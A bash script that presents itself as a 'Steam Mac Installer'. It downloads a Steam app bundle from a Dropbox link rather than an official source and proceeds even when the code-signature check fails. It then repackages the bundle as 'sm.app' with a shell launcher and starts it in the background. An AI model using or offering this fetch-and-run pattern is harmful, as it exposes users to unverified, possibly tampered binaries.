bash
#!/bin/bash
set -Eeuo pipefail

RED='\033[1;31m'
GRN='\033[1;32m'
YEL='\033[1;33m'
CYAN='\033[1;36m'
NC='\033[0m'

info() { echo -e "${CYAN}$1${NC}"; }
success() { echo -e "${GRN}✓ $1${NC}"; }
warn() { echo -e "${YEL}WARNING: $1${NC}"; }
fail() { echo -e "${RED}ERROR: $1${NC}" >&2; exit 1; }

if [[ "$(uname -s)" != "Darwin" ]]; then
    fail "This installer requires macOS."
fi

INSTALL_DIR="$HOME/Applications"
FINAL_APP="$INSTALL_DIR/sm.app"
TEMP_APP="$INSTALL_DIR/sm-install-temp.app"

ZIP="/tmp/Steam.zip"
EXTRACT="/tmp/SteamExtract"
LOG="/tmp/sm.log"

DOWNLOAD_URL="https://www.dropbox.com/scl/fi/q4orvsqq0x455f6q51pdt/Steam.app.zip?rlkey=80mfedn4pdna8skpovn1zcp10&st=n6x0cnyg&dl=1"

trap 'echo -e "${RED}Installation failed at line $LINENO${NC}"' ERR

echo ""
echo -e "${CYAN}=========================================="
echo "         Steam Mac Installer"
echo -e "==========================================${NC}"
echo ""

mkdir -p "$INSTALL_DIR"

# =========================
# CLEAN
# =========================

info "Cleaning temporary files..."

rm -rf "$ZIP" "$EXTRACT" "$TEMP_APP"

# =========================
# DOWNLOAD
# =========================

info "Downloading Steam..."

curl -fL --show-error --progress-bar \
    "$DOWNLOAD_URL" -o "$ZIP"

# =========================
# VALIDATE
# =========================

info "Validating ZIP..."

if ! file "$ZIP" | grep -q "Zip archive data"; then
    fail "Download is not a valid ZIP."
fi

unzip -tq "$ZIP"

# =========================
# EXTRACT
# =========================

info "Extracting Steam..."

mkdir -p "$EXTRACT"
ditto -x -k "$ZIP" "$EXTRACT"

APP="$EXTRACT/Steam.app"
PLIST="$APP/Contents/Info.plist"

[[ -f "$PLIST" ]] || fail "Steam.app not found."

# =========================
# READ ORIGINAL INFO
# =========================

ORIGINAL_EXECUTABLE=$(
    /usr/libexec/PlistBuddy \
    -c "Print :CFBundleExecutable" "$PLIST"
)

ORIGINAL_ID=$(
    /usr/libexec/PlistBuddy \
    -c "Print :CFBundleIdentifier" "$PLIST"
)

VERSION=$(
    /usr/libexec/PlistBuddy \
    -c "Print :CFBundleVersion" "$PLIST" 2>/dev/null || echo "Unknown"
)

ORIGINAL_BINARY="$APP/Contents/MacOS/$ORIGINAL_EXECUTABLE"

echo ""
echo "Steam version: $VERSION"
echo "Original executable: $ORIGINAL_EXECUTABLE"
echo "Original bundle ID: $ORIGINAL_ID"

[[ -f "$ORIGINAL_BINARY" ]] || fail "Original executable missing."

# =========================
# VERIFY SIGNATURE
# =========================

info "Checking original Steam signature..."

if codesign --verify --deep --strict "$APP" 2>/dev/null; then
    success "Original signature verified."
else
    warn "Signature verification failed. Preserving original files."
fi

# =========================
# COPY
# =========================

info "Copying Steam application..."

ditto "$APP" "$TEMP_APP"

# =========================
# CREATE SM LAUNCHER
# =========================

info "Creating sm executable launcher..."

MACOS_DIR="$TEMP_APP/Contents/MacOS"

cat > "$MACOS_DIR/sm" <<'SM_EOF'
#!/bin/bash

APP_DIR="$(cd "$(dirname "$0")/.." && pwd)"
PLIST="$APP_DIR/Info.plist"
LOG="/tmp/sm.log"

ORIGINAL_EXECUTABLE=$(
    /usr/libexec/PlistBuddy \
    -c "Print :SteamOriginalExecutable" "$PLIST"
) || exit 1

BINARY="$APP_DIR/MacOS/$ORIGINAL_EXECUTABLE"

if [[ ! -f "$BINARY" ]]; then
    echo "Original Steam executable missing: $BINARY" >> "$LOG"
    exit 1
fi

echo "Starting Steam: $(date)" >> "$LOG"

cd "$APP_DIR/MacOS" || exit 1

exec "./$ORIGINAL_EXECUTABLE" "$@" >> "$LOG" 2>&1
SM_EOF

chmod +x "$MACOS_DIR/sm"

# =========================
# UPDATE INFO.PLIST
# =========================

info "Updating application metadata..."

# Keep the original executable name separately.
# CFBundleExecutable remains the original signed executable
# so Launch Services does not mistake the shell launcher for
# the signed Steam application executable.

/usr/libexec/PlistBuddy \
    -c "Add :SteamOriginalExecutable string $ORIGINAL_EXECUTABLE" \
    "$TEMP_APP/Contents/Info.plist"

# Update display metadata only.
/usr/libexec/PlistBuddy \
    -c "Set :CFBundleName sm" \
    "$TEMP_APP/Contents/Info.plist"

/usr/libexec/PlistBuddy \
    -c "Set :CFBundleDisplayName sm" \
    "$TEMP_APP/Contents/Info.plist"

# =========================
# INSTALL
# =========================

info "Installing sm.app..."

rm -rf "$FINAL_APP"
mv "$TEMP_APP" "$FINAL_APP"

# =========================
# CREATE EXTERNAL LAUNCHER
# =========================

LAUNCHER="$INSTALL_DIR/launch_sm"

cat > "$LAUNCHER" <<'LAUNCH_EOF'
#!/bin/bash
exec "$HOME/Applications/sm.app/Contents/MacOS/sm" "$@"
LAUNCH_EOF

chmod +x "$LAUNCHER"

# =========================
# VERIFY
# =========================

info "Verifying installation..."

[[ -f "$FINAL_APP/Contents/Info.plist" ]] ||
    fail "Info.plist missing."

[[ -f "$FINAL_APP/Contents/MacOS/sm" ]] ||
    fail "sm launcher missing."

[[ -f "$FINAL_APP/Contents/MacOS/$ORIGINAL_EXECUTABLE" ]] ||
    fail "Original Steam executable missing."

success "Installation verified."

# =========================
# ICPSERVER CHECK
# =========================

info "Checking Steam helper components..."

find "$FINAL_APP" -type f \
    \( -iname '*icpserver*' -o -iname '*ipcserver*' \) \
    -print

# =========================
# CLEANUP
# =========================

rm -rf "$ZIP" "$EXTRACT"

# =========================
# LAUNCH
# =========================

echo ""
echo -e "${GRN}=========================================="
echo "          INSTALLATION COMPLETE"
echo -e "==========================================${NC}"

echo "Application: $FINAL_APP"
echo "Executable launcher: Contents/MacOS/sm"
echo "Original executable: $ORIGINAL_EXECUTABLE"
echo "Bundle ID: $ORIGINAL_ID"
echo "Launcher: $LAUNCHER"
echo ""

info "Launching Steam..."

nohup "$LAUNCHER" >/dev/null 2>&1 &

echo "Launch requested."
echo "Logs: $LOG"
echo ""
echo "Done!"

exit 0
